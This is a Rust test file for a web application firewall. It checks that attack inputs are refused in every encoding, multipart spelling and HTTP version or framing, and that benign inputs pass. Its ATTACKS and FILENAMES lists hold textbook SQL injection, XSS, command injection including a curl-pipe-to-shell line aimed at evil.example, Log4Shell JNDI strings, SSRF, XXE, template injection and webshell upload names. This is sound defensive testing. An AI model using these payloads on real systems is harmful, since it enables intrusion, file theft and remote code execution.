//! The same value in another encoding that an application reads alike gets
//! the same answer: what the WAF refuses in one it refuses in all of them
//! (#201). The rules are the gateway's defaults (the CRS and the semantic
//! engine), blocking.
//!
//! Only encodings that common server frameworks decode to the same value
//! are compared (`waf_reencode/carriers.rs`):
//! - query and form: percent-encoding more or fewer bytes (RFC 3986 §2.1),
//!   hex digits of either case, `+` for a space, the parameter's place among
//!   others;
//! - media types: their case and parameters (RFC 9110 §8.3), and the JSON and
//!   XML types the gateway allows;
//! - `multipart/form-data` (RFC 7578): the spelling of part headers, other
//!   parts around one;
//! - JSON: string escapes and whitespace (RFC 8259);
//! - XML: entity and character references, CDATA sections, comments and
//!   processing instructions inside text (XML 1.0);
//! - the HTTP version and how a body is framed (chunked, DATA frames, split
//!   writes, `Content-Encoding`).
//!
//! Not compared: a body under a content type that names another format than
//! its own (XML sent as a form): only an application that ignores the type
//! reads it alike.
//!
//! The fuzz target `waf_reencode` checks the same relation on generated
//! values.

use std::fmt::Write as _;
use std::io::Write as _;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;

use bytes::{Buf, Bytes};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use wafi_auth::keys::KeyStore;
use wafi_core::App;
use wafi_core::config::{Config, SecurityConfig, Site, SiteKind, Tls};
use wafi_core::scope::ScopeKey;
use wafi_core::waf::{RequestHead, Waf, WafConfig};
use wafi_gateway::{Settings, build_parts};
use wafi_http_types::HeaderMap;

mod carriers;
use carriers::{CARRIERS, Carrier, FILE_CARRIERS, Req};

/// Attack values every carrier must refuse: textbook ones, one or more per
/// class.
const ATTACKS: &[(&str, &str)] = &[
    ("sqli", "1' OR '1'='1"),
    ("sqli", "1' UNION SELECT password FROM users--"),
    ("sqli", "1; DROP TABLE users--"),
    ("sqli", "1 AND SLEEP(5)"),
    ("sqli", "' OR 1=1#"),
    ("sqli", "1 UNION ALL SELECT NULL,NULL,@@version"),
    ("sqli", "1'\nUNION\nSELECT\tpassword\nFROM users--"),
    ("xss", "<script>alert(document.cookie)</script>"),
    ("xss", "<img src=x onerror=alert(1)>"),
    ("xss", "\"><svg onload=alert(1)>"),
    ("xss", "<iframe src=\"javascript:alert(1)\">"),
    ("rce", "; cat /etc/passwd"),
    ("rce", "$(cat /etc/passwd)"),
    ("rce", "&& curl http://evil.example/x.sh | sh"),
    ("lfi", "../../../../etc/passwd"),
    ("lfi", "..\\..\\..\\windows\\win.ini"),
    ("lfi", "/etc/shadow"),
    ("lfi", "file:///etc/passwd"),
    ("ssrf", "http://169.254.169.254/latest/meta-data/"),
    ("ssrf", "gopher://127.0.0.1:6379/_FLUSHALL"),
    ("php", "<?php system($_GET['c']); ?>"),
    (
        "php",
        "php://filter/convert.base64-encode/resource=index.php",
    ),
    ("java", "${jndi:ldap://evil.example/a}"),
    ("java", "${${lower:j}ndi:ldap://evil.example/a}"),
    ("java", "java.lang.Runtime.getRuntime().exec(\"id\")"),
    (
        "template",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
    ),
    ("template", "{{config.__class__.__init__.__globals__}}"),
    ("ldap", "*)(uid=*))(|(uid=*"),
    ("xpath", "' or count(//user)>0 or 'a'='a"),
    (
        "xxe",
        "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>",
    ),
    ("deser", "O:8:\"stdClass\":1:{s:4:\"test\";s:2:\"ok\";}"),
];

/// Values every carrier must pass: were a carrier refused by itself, the
/// attacks in it would prove nothing.
const BENIGN: &[&str] = &[
    "order 42 for Alex, delivery before Friday",
    "Müller & Sons <info@example.com>",
    "line one\nline two\ttabbed",
];

/// File names every multipart spelling must pass.
const BENIGN_FILENAMES: &[&str] = &[
    "photo.png",
    "my.photos.zip",
    "graph.ph.d.pdf",
    "about-php.txt",
    "sess_report.pdf",
    "version.txt",
    "config.json",
    "modules.zip",
    "htaccess.txt",
    "my.web.config.bak",
    "php.ini.md",
];

/// File names every multipart spelling must refuse.
const FILENAMES: &[&str] = &[
    "shell.jsp",
    "shell.jspx",
    "shell.php",
    "shell.phtml",
    "index.php5",
    "sess_0123456789abcdefghij",
    ".htaccess",
    ".HtPasswd",
    ".user.ini",
    "web.config",
    "Web.Config. ",
    "web.config::$DATA",
    "php.ini",
    "../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "${jndi:ldap://evil.example/a}",
];

/// Whether the WAF refuses `req`, as the gateway asks it.
fn refused(waf: &Waf, req: &Req) -> bool {
    let mut headers = HeaderMap::new();
    headers.insert("host", "app.example".parse().unwrap());
    headers.insert("accept", "*/*".parse().unwrap());
    headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
    if let Some(content_type) = &req.content_type {
        headers.insert("content-type", content_type.parse().unwrap());
        headers.insert("content-length", req.body.len().into());
    }
    let scope = ScopeKey::site("app");
    let head = RequestHead {
        method: if req.content_type.is_some() {
            "POST"
        } else {
            "GET"
        },
        uri: &req.uri,
        version: "HTTP/1.1",
        headers: &headers,
        authority: None,
        peer: "203.0.113.7:5000".parse().unwrap(),
        scope: Some(&scope),
    };
    waf.check_body(&head, &req.body)
        .is_some_and(|v| !v.detect_only)
}

/// Where `value` is not answered `want`: the carriers that answered
/// otherwise. No value is printed.
fn differing(waf: &Waf, carriers: &[Carrier], value: &str, want: bool) -> Vec<&'static str> {
    carriers
        .iter()
        .filter_map(|(name, carry)| {
            let req = carry(value)?;
            (refused(waf, &req) != want).then_some(*name)
        })
        .collect()
}

fn repo(path: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .join(path)
}

struct Running {
    addr: SocketAddr,
    udp: SocketAddr,
    cert: rustls::pki_types::CertificateDer<'static>,
    app: Arc<App>,
    _dir: wafi_common::scratch::Scratch,
}

/// A gateway with the default rules blocking, one proxy site, TLS and
/// HTTP/3.
async fn start() -> Running {
    start_with("[defaults]\nwaf = { mode = \"block\" }\n").await
}

/// [`start`] with the security policy `policy`.
async fn start_with(policy: &str) -> Running {
    let upstream = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let backend = upstream.local_addr().unwrap();
    let ok = || async { "ok" };
    let router = wafi_http::router::Router::new().fallback(ok);
    tokio::spawn(async move { wafi_http::router::serve(upstream, router).await.unwrap() });

    let dir = wafi_common::scratch::Scratch::dir("wafi-reencode");
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    std::fs::write(dir.join("cert.pem"), generated.cert.pem()).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    std::fs::write(dir.join("policy.toml"), policy).unwrap();
    let config = Config {
        security: SecurityConfig {
            policy_file: Some(dir.join("policy.toml")),
            ..SecurityConfig::default()
        },
        listen: "127.0.0.1:0".parse().unwrap(),
        admin_listen: "127.0.0.1:0".parse().unwrap(),
        admin_token_file: "unused".into(),
        request_log: None,
        http3: true,
        tls: Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
            certificates: Vec::new(),
        }),
        sites: vec![Site {
            name: "app".into(),
            hosts: vec!["localhost".into(), "app.example".into()],
            kind: SiteKind::proxy(),
            upstreams: vec![format!("http://{backend}")],
            ..Default::default()
        }],
        waf: Some(WafConfig {
            crs: Some(repo("third_party/coreruleset")),
            semantic: true,
            before_crs: Vec::new(),
            rules: Vec::new(),
        }),
        ..Config::default()
    };
    let running = build_parts(Settings::new(config, KeyStore::from_entries(Vec::new()))).unwrap();
    let (gw, app) = (running.gateway.clone(), running.gateway.app.clone());

    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let addr = listener.local_addr().unwrap();
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let udp = socket.local_addr().unwrap();
    // Never stopped: the sender lives for the test.
    let (stop, stopped) = tokio::sync::watch::channel(false);
    std::mem::forget(stop);
    tokio::spawn(wafi_core::edge::serve_public(
        app.clone(),
        wafi_core::public_service(gw.clone()),
        listener,
        wafi_core::edge::tls_config(&app).unwrap(),
        stopped.clone(),
    ));
    tokio::spawn(wafi_core::http3::serve(
        app.clone(),
        wafi_core::public_router(gw),
        socket,
        wafi_core::edge::tls_config(&app).unwrap().unwrap().config,
        stopped,
    ));
    Running {
        addr,
        udp,
        cert: generated.cert.der().clone(),
        app,
        _dir: dir,
    }
}

#[tokio::test]
async fn an_attack_is_refused_in_every_encoding() {
    let running = start().await;
    let waf = running.app.waf().expect("the WAF is loaded");
    let mut wrong = Vec::new();
    for (i, value) in BENIGN.iter().enumerate() {
        for carrier in differing(&waf, CARRIERS, value, false) {
            wrong.push(format!("benign value {i} refused in: {carrier}"));
        }
    }
    for (i, name) in BENIGN_FILENAMES.iter().enumerate() {
        for carrier in differing(&waf, FILE_CARRIERS, name, false) {
            wrong.push(format!("benign file name {i} refused in: {carrier}"));
        }
    }
    for (i, (class, value)) in ATTACKS.iter().enumerate() {
        let passed = differing(&waf, CARRIERS, value, true);
        if !passed.is_empty() {
            wrong.push(format!("attack {i} ({class}) passes in: {passed:?}"));
        }
    }
    for (i, name) in FILENAMES.iter().enumerate() {
        let passed = differing(&waf, FILE_CARRIERS, name, true);
        if !passed.is_empty() {
            wrong.push(format!("file name {i} passes in: {passed:?}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// One JSON document is judged alike as `application/json` and as a type no
/// processor takes, where it is read as JSON too: a string that only mentions
/// an operator passes, the structures of an attack do not.
#[tokio::test]
async fn a_json_document_is_judged_alike_whatever_type_declares_it() {
    let running = start().await;
    let waf = running.app.waf().expect("the WAF is loaded");
    let mut wrong = Vec::new();
    for (i, (document, attack)) in [
        (r#"{"q":"\u0022\u003e\u0043\u0031\u0061\u0028\u006c\u0065\u005b\u0024\u006e\u0065\u005d\u005d\u003e\u0029\u003e\u0055"}"#, false),
        (r#"{"q":{"$ne":null}}"#, true),
        (r#"{"q":{"__proto__":{"admin":true}}}"#, true),
        (
            r#"{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil.example/a"}"#,
            true,
        ),
        (
            r#"{"q":"<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>"}"#,
            true,
        ),
    ]
    .into_iter()
    .enumerate()
    {
        for content_type in ["application/json", "text/plain", "application/csp-report"] {
            let req = Req {
                uri: "/".into(),
                content_type: Some(content_type.into()),
                body: document.into(),
            };
            if refused(&waf, &req) != attack {
                wrong.push(format!("document {i} as {content_type}: expected {attack}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A route's accepted upload types (`waf.uploads`) judge the name in every
/// multipart spelling: the accepted pass in all of them, the rest, double
/// extensions and trailing dots and spaces included, are refused in all.
#[tokio::test]
async fn an_upload_allow_list_holds_in_every_encoding() {
    let running = start_with(
        "[defaults]\nwaf = { mode = \"block\" }\n\
         [sites.app]\nwaf = { uploads = { extensions = [\"png\", \"jpg\"] } }\n",
    )
    .await;
    let waf = running.app.waf().expect("the WAF is loaded");
    let mut wrong = Vec::new();
    for (i, name) in ["photo.png", "PHOTO.JPG", "my.photos.2024.png"]
        .iter()
        .enumerate()
    {
        for carrier in differing(&waf, FILE_CARRIERS, name, false) {
            wrong.push(format!("accepted name {i} refused in: {carrier}"));
        }
    }
    for (i, name) in [
        "tool.exe",
        "photo",
        "photo.png.",
        "photo.png ",
        "photo.png.exe",
        "shell.phtml.png",
        "photo.jpg::$DATA",
        "shell%2ephp.png",
    ]
    .iter()
    .enumerate()
    {
        let passed = differing(&waf, FILE_CARRIERS, name, true);
        if !passed.is_empty() {
            wrong.push(format!("refused name {i} passes in: {passed:?}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A quoted boundary is left out of the header inspection (210013) only when
/// the one `Content-Type` header is nothing else.
#[tokio::test]
async fn an_attack_beside_a_quoted_boundary_is_refused() {
    const ATTACK: &str = "1' UNION SELECT password FROM users--";
    const QUOTED: &str = "multipart/form-data; boundary=\"----=_Part_1\"";
    let running = start().await;
    let waf = running.app.waf().expect("the WAF is loaded");
    let found_in_header = |content_types: &[&str]| {
        let mut headers = HeaderMap::new();
        headers.insert("host", "app.example".parse().unwrap());
        headers.insert("accept", "*/*".parse().unwrap());
        headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
        for content_type in content_types {
            headers.append("content-type", content_type.parse().unwrap());
        }
        let scope = ScopeKey::site("app");
        let head = RequestHead {
            method: "POST",
            uri: "/search",
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: Some(&scope),
        };
        waf.check_head(&head)
            .is_some_and(|v| v.rules.iter().any(|r| r == "210004"))
    };
    assert!(!found_in_header(&[QUOTED]));
    assert!(!found_in_header(&[&format!("{QUOTED}; charset=utf-8")]));
    for content_types in [
        &[&*format!("{QUOTED}; q={ATTACK}")][..],
        &[QUOTED, ATTACK],
        &[&format!("multipart/form-data; boundary=\"{ATTACK}\"")],
        &[&format!("text/plain; boundary=\"{ATTACK}\"")],
    ] {
        assert!(found_in_header(content_types), "{content_types:?}");
    }
}

// Transport: the same request over each HTTP version and framing.

fn tls(cert: &rustls::pki_types::CertificateDer<'static>, alpn: &[u8]) -> rustls::ClientConfig {
    let mut roots = rustls::RootCertStore::empty();
    roots.add(cert.clone()).unwrap();
    let mut crypto = rustls::ClientConfig::builder_with_provider(Arc::new(
        rustls::crypto::aws_lc_rs::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .unwrap()
    .with_root_certificates(roots)
    .with_no_client_auth();
    crypto.alpn_protocols = vec![alpn.to_vec()];
    crypto
}

async fn tls_stream(
    running: &Running,
    alpn: &[u8],
) -> tokio_rustls::client::TlsStream<tokio::net::TcpStream> {
    let tcp = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    tokio_rustls::TlsConnector::from(Arc::new(tls(&running.cert, alpn)))
        .connect("localhost".try_into().unwrap(), tcp)
        .await
        .unwrap()
}

#[derive(Clone, Copy, Debug)]
enum Framing {
    /// HTTP/1.1 with `Content-Length`, head and body each in one write.
    Length,
    /// HTTP/1.1, the whole request written a few bytes at a time.
    SplitWrites,
    /// HTTP/1.1 chunked, chunks of this size.
    Chunked(usize),
    /// HTTP/2, DATA frames of this size.
    H2(usize),
    /// HTTP/3, DATA frames of this size.
    H3(usize),
}

const FRAMINGS: &[Framing] = &[
    Framing::Length,
    Framing::SplitWrites,
    Framing::Chunked(1),
    Framing::Chunked(7),
    Framing::H2(usize::MAX),
    Framing::H2(3),
    Framing::H3(usize::MAX),
    Framing::H3(3),
];

fn pieces(body: &[u8], size: usize) -> Vec<Bytes> {
    body.chunks(size.min(body.len().max(1)))
        .map(Bytes::copy_from_slice)
        .collect()
}

/// The status of `req` sent with `framing`, its body encoded as `encoding`
/// says (already applied).
async fn status(running: &Running, req: &Req, encoding: Option<&str>, framing: Framing) -> u16 {
    let method = if req.content_type.is_some() {
        "POST"
    } else {
        "GET"
    };
    let mut headers = vec![
        ("user-agent", "Mozilla/5.0".to_string()),
        ("accept", "*/*".to_string()),
    ];
    if let Some(content_type) = &req.content_type {
        headers.push(("content-type", content_type.clone()));
    }
    if let Some(encoding) = encoding {
        headers.push(("content-encoding", encoding.to_string()));
    }
    match framing {
        Framing::Length | Framing::SplitWrites | Framing::Chunked(_) => {
            let mut head = format!(
                "{method} {} HTTP/1.1\r\nhost: localhost\r\nconnection: close\r\n",
                req.uri
            );
            for (name, value) in &headers {
                let _ = write!(head, "{name}: {value}\r\n");
            }
            let mut body = Vec::new();
            match framing {
                Framing::Chunked(size) if req.content_type.is_some() => {
                    head.push_str("transfer-encoding: chunked\r\n");
                    for piece in pieces(&req.body, size) {
                        let _ = write!(body, "{:x}\r\n", piece.len());
                        body.extend_from_slice(&piece);
                        body.extend_from_slice(b"\r\n");
                    }
                    body.extend_from_slice(b"0\r\n\r\n");
                }
                _ => {
                    if req.content_type.is_some() {
                        let _ = write!(head, "content-length: {}\r\n", req.body.len());
                    }
                    body = req.body.clone();
                }
            }
            head.push_str("\r\n");
            let mut stream = tls_stream(running, b"http/1.1").await;
            // A refusal may close the connection before the body is out.
            if matches!(framing, Framing::SplitWrites) {
                let mut all = head.into_bytes();
                all.extend_from_slice(&body);
                for piece in all.chunks(5) {
                    if stream.write_all(piece).await.is_err() || stream.flush().await.is_err() {
                        break;
                    }
                }
            } else {
                let _ = stream.write_all(head.as_bytes()).await;
                let _ = stream.flush().await;
                let _ = stream.write_all(&body).await;
                let _ = stream.flush().await;
            }
            let mut reply = Vec::new();
            let _ = stream.read_to_end(&mut reply).await;
            std::str::from_utf8(reply.get(9..12).unwrap_or_default())
                .ok()
                .and_then(|s| s.parse().ok())
                .expect("an HTTP/1.1 status line")
        }
        Framing::H2(size) => {
            let stream = tls_stream(running, b"h2").await;
            let (client, connection) = h2::client::handshake(stream).await.unwrap();
            tokio::spawn(connection);
            let mut request = http1::Request::builder()
                .method(method)
                .uri(format!("https://localhost{}", req.uri));
            for (name, value) in &headers {
                request = request.header(*name, value);
            }
            let end = req.content_type.is_none();
            let (response, mut send) = client
                .ready()
                .await
                .unwrap()
                .send_request(request.body(()).unwrap(), end)
                .unwrap();
            if !end {
                let parts = pieces(&req.body, size);
                let last = parts.len().saturating_sub(1);
                for (i, part) in parts.into_iter().enumerate() {
                    // The stream may be reset by a refusal already sent.
                    if send.send_data(part, i == last).is_err() {
                        break;
                    }
                }
            }
            response.await.unwrap().status().as_u16()
        }
        Framing::H3(size) => {
            let quic = quinn::crypto::rustls::QuicClientConfig::try_from(tls(&running.cert, b"h3"))
                .unwrap();
            let mut endpoint = quinn::Endpoint::client("127.0.0.1:0".parse().unwrap()).unwrap();
            endpoint.set_default_client_config(quinn::ClientConfig::new(Arc::new(quic)));
            let connection = endpoint
                .connect(running.udp, "localhost")
                .unwrap()
                .await
                .unwrap();
            let (mut driver, mut send) =
                h3::client::new(h3_quinn::Connection::new(connection.clone()))
                    .await
                    .unwrap();
            tokio::spawn(async move {
                let _ = std::future::poll_fn(|cx| driver.poll_close(cx)).await;
            });
            let mut request = http1::Request::builder().method(method).uri(format!(
                "https://localhost:{}{}",
                running.udp.port(),
                req.uri
            ));
            for (name, value) in &headers {
                request = request.header(*name, value);
            }
            let mut stream = send.send_request(request.body(()).unwrap()).await.unwrap();
            if req.content_type.is_some() {
                for part in pieces(&req.body, size) {
                    if stream.send_data(part).await.is_err() {
                        break;
                    }
                }
            }
            let _ = stream.finish().await;
            let response = stream.recv_response().await.unwrap();
            while let Ok(Some(mut chunk)) = stream.recv_data().await {
                chunk.advance(chunk.remaining());
            }
            let status = response.status().as_u16();
            connection.close(0u32.into(), b"");
            status
        }
    }
}

fn gzip(data: &[u8]) -> Vec<u8> {
    let mut out = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    out.write_all(data).unwrap();
    out.finish().unwrap()
}

fn deflate(data: &[u8]) -> Vec<u8> {
    let mut out = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    out.write_all(data).unwrap();
    out.finish().unwrap()
}

#[tokio::test]
async fn an_attack_is_refused_over_every_http_version_and_framing() {
    let running = start().await;
    // One per class is enough here: what differs is the transport.
    let mut seen = Vec::new();
    let attacks = ATTACKS.iter().filter(|(class, _)| {
        let new = !seen.contains(class);
        seen.push(class);
        new
    });
    let values: Vec<(&str, &str, u16)> = std::iter::once(("benign", BENIGN[0], 200))
        .chain(attacks.map(|&(class, value)| (class, value, 403)))
        .collect();
    let carriers = ["query", "form", "multipart", "json", "xml"];
    let mut wrong = Vec::new();
    for (class, value, want) in values {
        for name in carriers {
            let (_, carry) = CARRIERS.iter().find(|(n, _)| *n == name).unwrap();
            let req = carry(value).unwrap();
            for &framing in FRAMINGS {
                let got = status(&running, &req, None, framing).await;
                if got != want {
                    wrong.push(format!("{class} in {name}, {framing:?}: {got}, not {want}"));
                }
            }
            if req.content_type.is_none() {
                continue;
            }
            for (encoding, encode) in [("gzip", gzip as fn(&[u8]) -> Vec<u8>), ("deflate", deflate)]
            {
                let encoded = Req {
                    uri: req.uri.clone(),
                    content_type: req.content_type.clone(),
                    body: encode(&req.body),
                };
                let got = status(&running, &encoded, Some(encoding), Framing::Length).await;
                if got != want {
                    wrong.push(format!("{class} in {name}, {encoding}: {got}, not {want}"));
                }
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
